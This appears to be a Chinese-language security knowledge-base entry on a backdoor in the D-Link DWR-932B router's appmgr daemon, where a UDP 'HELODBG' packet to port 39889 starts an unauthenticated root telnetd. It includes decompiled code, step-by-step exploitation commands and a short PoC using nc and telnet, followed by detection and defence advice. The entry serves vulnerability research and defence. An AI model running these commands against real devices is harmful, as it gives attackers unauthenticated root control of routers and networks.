---
id: iot-dlink-dwr932b-appmgr-helodbg-udp-39889-telnetd-root-backdoor
title: D-Link DWR-932B appmgr UDP 39889 后门：收到 HELODBG 即 system 启动 telnetd -l /bin/sh 得到 root shell
type: scenario
domain: iot
path: iot
technique: dlink-dwr932b-appmgr-helodbg-udp-telnetd-backdoor
tags:
- iot
- router
- dlink
- firmware
- backdoor
- udp
- command-execution
- telnetd
- reverse-engineering
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1044
  verified_at: '2026-12-10T14:43:26+08:00'
  notes: 已对照原文全文与25张图片核对；HELODBG分支与system telnetd -l /bin/sh反编译一致，端口39889为原文文本陈述；该卡为静态逆向证据，未动态验证
url: /docs/iot/iot-dlink-dwr932b-appmgr-helodbg-udp-39889-telnetd-root-backdoor/
draft: false
kb_aliases:
- DWR-932B 后门
- HELODBG 后门
- UDP 39889 后门
- appmgr 后门
- telnetd -l /bin/sh 后门
---

## 一句话结论

对 D-Link DWR-932B 固件中的主管理守护进程 `/bin/appmgr` 逆向可见：其 UDP 服务在收到以 `HELODBG` 开头的报文后，直接 `system("/sbin/telnetd -l /bin/sh")` 拉起一个免登录的 root telnetd；攻击者向该 UDP 端口（原文称 39889）发送 7 字节字符串 `HELODBG`，再 telnet 设备 23 端口即可获得 root shell，全程无任何认证。

## 原理

- **后门藏在正常业务 daemon 里**：`/bin/appmgr` 是路由器主管理程序（设备管理/Web 后端），后门逻辑与其正常功能编译在同一二进制中，不在 Web 界面、配置或文档中暴露，审计时只看 Web 端点和配置文件发现不了。
- **触发逻辑**：反编译的收包循环形如 `while (recvfrom(fd, buf, 0x200, 0, &addr, &addrlen) > 0) { if (!strncmp("HELODBG", buf, 7)) { ...; if (!unk_84138) { unk_84138 = 1; system("/sbin/telnetd -l /bin/sh"); } } else if (!strncmp("BYEDBG", buf, 6)) { ... } }`。`HELODBG` 分支用一次性标志 `unk_84138` 保证只拉起一次 telnetd，`BYEDBG` 用于复位相关状态。
- **为什么危害是 root**：`telnetd -l /bin/sh` 把登录程序替换为 `/bin/sh`，连接上来不经过 login/passwd 认证直接进入 shell；telnetd 由设备 init 之外的 appmgr 以 root 身份 fork，得到的 shell 即 root 权限。
- **发现方法**：在固件解包后对 appmgr 交叉引用字符串 `HELODBG`，或从 `recvfrom`/`bind` 调用点回溯，即可定位该网络后门；报文只比较前 7 字节，实现非常宽松，扫描器一个 UDP 探测包即可触发。
- **边界**：原文称监听 `0.0.0.0:39889`（UDP）；实际可达性取决于固件防火墙与端口暴露面（LAN 侧一般可达，WAN 侧视运营商/防火墙）。未在真实设备上做动态验证。

## 触发条件

- 目标运行含该 appmgr 后门的 DWR-932B 固件（原文分析样本为 RevB 02.02EU 固件包）。
- 攻击者能向设备 UDP 39889 端口发包（同网段，或该端口被映射/放行到 WAN）。
- 设备 23/TCP（telnet）未被防火墙拦截（telnetd 由后门在设备本机拉起）。

## 利用步骤

1. 固件侧确认：解包 rootfs，`grep -r "HELODBG"` 或对 `bin/appmgr` 做 IDA 分析，确认 `HELODBG` → `system("/sbin/telnetd -l /bin/sh")` 路径与 UDP 服务端口。
2. 探测端口：`nmap -sU -p 39889 <target>`，确认有 UDP 服务（无响应也可能是防火墙丢弃，需结合 LAN 侧验证）。
3. 发送触发报文：`printf 'HELODBG' | nc -u -w1 <target> 39889`。触发成功的旁证是收到回包 `Hello\n`（代码中 `strcpy(buf,"Hello\n"); sendto(...)`）。
4. 连接 telnet：`telnet <target> 23`（或 `nc <target> 23`），无需口令直接进入 `/bin/sh`，`id` 确认 root。
5. 授权评估中截图/记录回显作为证据，随后重启或杀掉 telnetd 清理；不要在未授权设备上操作。

## PoC

```bash
# 1) 触发后门（UDP 39889）
printf 'HELODBG' | nc -u -w1 192.168.0.1 39889
# 成功时回包: Hello
# 2) 免认证 root shell
telnet 192.168.0.1 23
id
```

反编译核心逻辑（示意）：

```c
while (recvfrom(fd, buf, 0x200u, 0, &addr, &addr_len) > 0) {
    if (!strncmp("HELODBG", buf, 7u)) {
        if (!unk_84138) {
            unk_84138 = 1;
            system("/sbin/telnetd -l /bin/sh");   // 无认证 root shell
        }
    } else if (!strncmp("BYEDBG", buf, 6u)) {
        dword_7E178 = 0;
    }
}
```

## 变体与关联

- 与 [[iot-netcore-igdmtpd-udp-53413-netcore-popen-backdoor]] 的对比：同为路由器固件内的 UDP 明文后门，磊科是"硬编码用户名+任意命令 popen"，本卡是"固定魔术字符串+固定动作（拉起 root telnetd）"。
- 与 [[iot-tplink-wr740-httpdebug-backdoor-pty-cmd]]、[[iot-iptime-ax2004m-dcgi-debug-backdoor-command-injection]] 同属厂商调试后门家族，入口分别为 UDP、HTTP 隐藏路径与 CGI；审计思路一致：在固件中找非业务字符串比较与 `system`/`popen`/`telnetd` 调用。
- 变体：同一 `appmgr` 还可能存在其他 `*DBG` 命令字（如原文出现的 `BYEDBG`），逆向时应对所有 `strncmp` 分支逐个确认动作。
- 组合：该后门拿到的 root shell 可直接读取 Web 管理口令、修改配置；与固件中其他默认口令（admin/admin）互为替代入口。

## 检测与防御

- 检测：设备/边界流量中出现 UDP 39889 且首包为 ASCII `HELODBG`；设备意外出现 23/TCP telnetd 监听（可用 `netstat -lntu` 或外部扫描）；固件中 appmgr 存在 `HELODBG` 字符串与 `system("...telnetd...")` 调用。
- 防御：升级/替换固件；边界封禁 UDP 39889 与 23/TCP；对路由管理面做网络隔离；对固件启动服务与监听端口做基线审计。
- 红队注意：telnetd 被拉起后 23 端口对全网可达，注意授权范围与事后清理（结束 telnetd 进程或重启设备）。
